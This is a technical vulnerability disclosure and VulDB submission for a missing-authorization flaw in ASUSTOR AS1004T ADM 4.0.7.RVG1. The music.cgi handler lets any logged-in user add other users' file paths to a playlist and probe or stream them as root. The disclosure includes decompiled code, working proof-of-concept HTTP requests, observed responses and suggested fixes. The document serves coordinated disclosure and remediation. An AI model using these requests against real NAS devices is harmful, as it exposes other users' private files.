# [CVE-TBD] ASUSTOR AS1004T ADM 4.0.7.RVG1 Missing Authorization (CWE-863)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS1004T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: Missing Authorization (CWE-863)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A missing authorization vulnerability was discovered in ASUSTOR AS1004T firmware ADM 4.0.7.RVG1. The File Explorer music handler /portal/apis/fileExplorer/music.cgi verifies only that the request carries a valid session (Revive_Session(agent, 0), the non-administrator variant) and never checks the caller's share permissions. Its act=add action reads the "file" parameter, splits it on the ",:?" separator and stores the supplied absolute path verbatim in the caller's per-user playlist without resolving it through the virtual path layer or consulting file ACLs, so a value such as /volume1/home/admin/private_song.mp3 is accepted from any account. The act=live action then stats the stored path as root and, when the App Central ffmpeg package used by the music feature is installed, passes it to the transcoder and returns the audio stream. Reproduction: log in as a non-administrator account, POST act=add&idx=0&file=/volume1/home/admin/private_song.mp3%2C%3A%3F and then act=live&idx=1&sec=0&transfer=1; the live response carries audio response headers for the file inside another user's 0700 home directory, a nonexistent path returns error 5611, and the regular download endpoint /portal/apis/fileExplorer/download.cgi denies the same share file with error 5025 "Permission denied". Any authenticated user can therefore probe the existence of arbitrary files and, with the ffmpeg package installed, listen to audio files from shares and home directories they cannot access. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N (4.3).
```

---

## Technical Disclosure

### Summary

The ADM management portal exposes a personal music playlist through
`/portal/apis/fileExplorer/music.cgi`. The handler performs a session check with
the non-administrator variant `O_CGI_AGENT::Revive_Session(agent, 0)` and then
accepts filesystem paths from the `file` request parameter without any
share-level authorization check. Any authenticated NAS account can therefore add
a path that belongs to another user's home directory or to a share it cannot
access, and the handler accesses that path with the privileges of the CGI
process, which is root. A missing path and an existing-but-forbidden path are
distinguished by `act=live`, which stats the stored path and returns audio
response headers when it exists. When the App Central ffmpeg package that the
music feature uses as its transcoder is installed, the stored path is passed to
ffmpeg and the decoded audio is returned in the HTTP response.

### Affected Product

- Vendor: ASUSTOR
- Product: AS1004T (4-bay ARM NAS, Marvell Armada 370)
- Firmware: ADM **4.0.7.RVG1** (build 2024-07-16), image `ARM_4.0.7.RVG1.img`,
  SHA-256 `20f3fcd0090bb50d472105add1a432ede95a5dbcdcb8c63d32089a4668b60b85`
- Component: `/usr/builtin/webman/portal/apis/fileExplorer/music.cgi`
  (ARM32 EABI5, stripped) with `libapp.so.0.0` playlist helpers
- Web front end: lighttpd 1.4.58, TCP/8000 HTTP and TCP/8001 HTTPS; the CGI
  process runs as root (`server.username = "root"` in `lighttpd.conf`)
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

- Type: missing authorization / incorrect authorization (**CWE-863**), with
  unauthorized file access (**CWE-552**)
- Entry points: `POST /portal/apis/fileExplorer/music.cgi`, `act=add` and
  `act=live`
- Authentication: any valid NAS session (`Revive_Session(agent, 0)`); no
  administrator membership and no share ACL check

`act=add` copies each path segment of the `file` parameter verbatim into a
playlist entry and persists it:

```c
/* music.cgi, act=add branch */
v14 = (const char *)O_CGI_AGENT::Get_Param(agent, "file");
v30 = strlen(v14) + 1;
v31 = malloc(v30);
snprintf(v31, v30, "%s", v14);
while ( 1 )
{
    v34 = strstr(v33, ",:?");              /* playlist entry separator */
    if ( !v34 ) break;
    memset(s, 0, sizeof(s));
    memcpy(&s[264], v33, v34 - v33);       /* absolute path stored verbatim */
    if ( (Check_Codec_With_Ffmpeg(v35, &v95) || v95 != 1
          || !access("/usr/local/AppCentral/ffmpeg-patch/bin/ffmpeg", 0))
         && Get_Audio_Info() >= 0 )
    {
        sub_13070(&v61, s);                /* append entry */
        ++v49;
    }
    v33 = v34 + 3;
}
Set_Music_List(...);
```

No call to `Get_Abs_Path_From_Virtual_Path`, `Get_Share_Name_From_Path`,
`Get_User_All_Perm_Info_Of_File` or `Check_User_Perm_Of_File` appears in this
path, so the supplied path is neither resolved through the virtual path layer
nor checked against the caller's share permissions. The path may be an absolute
physical path such as `/volume1/home/admin/private_song.mp3`.

`act=live` loads the stored playlist, stats the entry and executes the
transcoder with the stored path:

```c
/* music.cgi, act=live branch */
Get_Music_List(...);
v44 = *(_DWORD *)((char *)v82 + v41);
if ( _lxstat64() == -1 )
    printf("{ \"success\": false, \"error_code\": %d, \"error_msg\": \"%s\" }\n",
           5611, "file not exist");
else if ( strrchr(path, 47) )
{
    snprintf(v93, 0x400u,
      "%s -i \"%s\" -v 0 -ss %.2f  -vn -f mp3 -b:a 128000 -ac 2 -",
      "/usr/local/AppCentral/ffmpeg/bin/ffmpeg", path, seek);
    As_System(v93);
}
```

The stat succeeds for files the caller cannot access because the CGI runs as
root, and the transcoder output is written to the HTTP response.

### Vulnerable Component / Function / Call Chain

```
POST /portal/apis/fileExplorer/music.cgi?act=add
  O_CGI_AGENT::Revive_Session(agent, 0)          (any account)
  main -> Get_Param("file") -> memcpy into playlist entry
        -> Set_Music_List()                       (path persisted verbatim)

POST /portal/apis/fileExplorer/music.cgi?act=live
  O_CGI_AGENT::Revive_Session(agent, 0)
  main -> Get_Music_List() -> _lxstat64(stored path)      (root)
        -> snprintf("... -i \"%s\" ...") -> As_System(ffmpeg)
        -> decoded audio written to stdout / HTTP response
```

### Authentication Requirements and Attack Conditions

- The attacker needs a valid session for any NAS account; no administrator
  membership is required. Local and domain accounts are sufficient.
- Network access to the ADM HTTP/HTTPS port is required (TCP/8000 or 8001).
- The attacker must know or guess a path. Share names and the
  `/volume1/home/<account>/` layout are predictable on ADM, and the handler
  itself provides an existence oracle through `act=live`.
- Returning audio content requires the App Central ffmpeg package that the
  music feature uses (`/usr/local/AppCentral/ffmpeg/bin/ffmpeg`); without it the
  handler still stats and accepts the path and returns the file's metadata and
  the existence result.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`.

1. Log in as any non-administrator account and keep the session id:

   ```
   POST /portal/apis/login.cgi
   act=login&account=user1&password=<password>&stay=1
   ```

2. Add a path that belongs to another user (the trailing `,:?` is the playlist
   separator used by the handler; it is URL-encoded as `%2C%3A%3F`):

   ```
   POST /portal/apis/fileExplorer/music.cgi?sid=<sid>
   act=add&idx=0&file=/volume1/home/admin/private_song.mp3%2C%3A%3F
   ```

   The handler answers `{"success": true}` and stores
   `Path = /volume1/home/admin/private_song.mp3` in the caller's playlist file.

3. Request playback:

   ```
   POST /portal/apis/fileExplorer/music.cgi?sid=<sid>
   act=live&idx=1&sec=0&transfer=1
   ```

   For the protected file the response carries the audio headers
   (`Content-Type: audio/mpeg`, `Content-Length` derived from the file) and the
   transcoded stream when ffmpeg is installed. For a nonexistent path the
   handler returns `{"success": false, "error_code": 5611, "error_msg": "file not exist"}`.

4. Control: the regular download endpoint denies the same protected file:

   ```
   POST /portal/apis/fileExplorer/download.cgi?sid=<sid>
   act=download&path=/private&total=1&file=secret2.mp3
   ```

   Response: `{"success": false, "error_code": 5025, "lacked_acl": 1,
   "error_msg": "Permission denied (-13)"}` - the share ACL is enforced on the
   download path but not by the music handler.

### Observed Results and Evidence

In a rehosted ADM 4.0.7.RVG1 environment (the original ARM CGI binaries under
qemu-arm user-mode emulation with the firmware's own libraries and root
filesystem), with a non-administrator session:

```
playlist after act=add:
  [List1]
  Path = /volume1/home/admin/private_song.mp3

act=live&idx=1&sec=0&transfer=1:
  Connection: keep-alive
  Keep-Alive: timeout=20
  Content-Type: audio/mpeg
  Date: ...
  Content-Length: 0

act=live&idx=2&sec=0&transfer=1   (nonexistent path added the same way):
  { "success": false, "error_code": 5611, "error_msg": "file not exist" }

control download.cgi for the same protected share file:
  { "success": false, "error_code": 5025, "lacked_acl": 1,
    "error_msg": "Permission denied (-13)" }
```

The home directory used in the test was mode `0700` and was not accessible to
the test account, and the regular download endpoint refused the same class of
protected file; the
music handler nevertheless stat'ed it and produced audio playback headers,
demonstrating that the access-control decision is absent on this path.

### Security Impact

A non-administrator user obtains a privileged file-existence oracle for the
whole NAS filesystem and can play audio files from shares and other users' home
directories that its account cannot access. With the ffmpeg package used by the
music feature installed, the decoded audio content is returned to the attacker,
breaking the share isolation that ADM otherwise enforces on the download
endpoint. The impact is confidentiality only: the handler does not write or
delete the referenced files.

### CWE and CVSS Vector

- CWE-863: Incorrect Authorization
- CWE-552: Files or Directories Accessible to External Parties
- CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N (4.3)

### Related CVEs / Novelty Analysis

- The public Full Disclosure advisory of 2026-10 for `music.cgi act=live`
  describes OS command injection through the stored filename (CWE-78) and the
  two-byte `As_System` escaping deny-list. That report does not describe share
  ACL enforcement or unauthorized file access through the playlist; this report
  documents a separate root cause (a missing authorization check on the `add`
  and `live` paths) with a different fix (ACL validation rather than
  argv-based execution).
- Team finding AS1004T-F1 covers the same `As_System` escaping weakness in
  `cifsdrive.cgi`; it is unrelated to the access-control defect reported here.
- NVD keyword searches for ASUSTOR music and File Explorer issues returned no
  matching CVE, and the ASUSTOR advisory index does not describe a music
  playlist permission bypass.
- No public report describing this authorization bypass was found.

### Suggested Remediation

- Resolve every playlist path with `Get_Abs_Path_From_Virtual_Path` and enforce
  `Get_User_All_Perm_Info_Of_File` read permission both when the entry is added
  and again when it is played, as the download handler already does.
- Restrict the playlist to shares the session user can read; reject absolute
  physical paths and paths outside the resolved share root.
- Run the music handler under an unprivileged service account so a missing
  check cannot expose files owned by other accounts.
- Do not persist raw filesystem paths; persist the share and file identifiers
  and resolve them at playback time.

### Disclosure Status

- Vendor notification: yes (coordinated by the team).
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
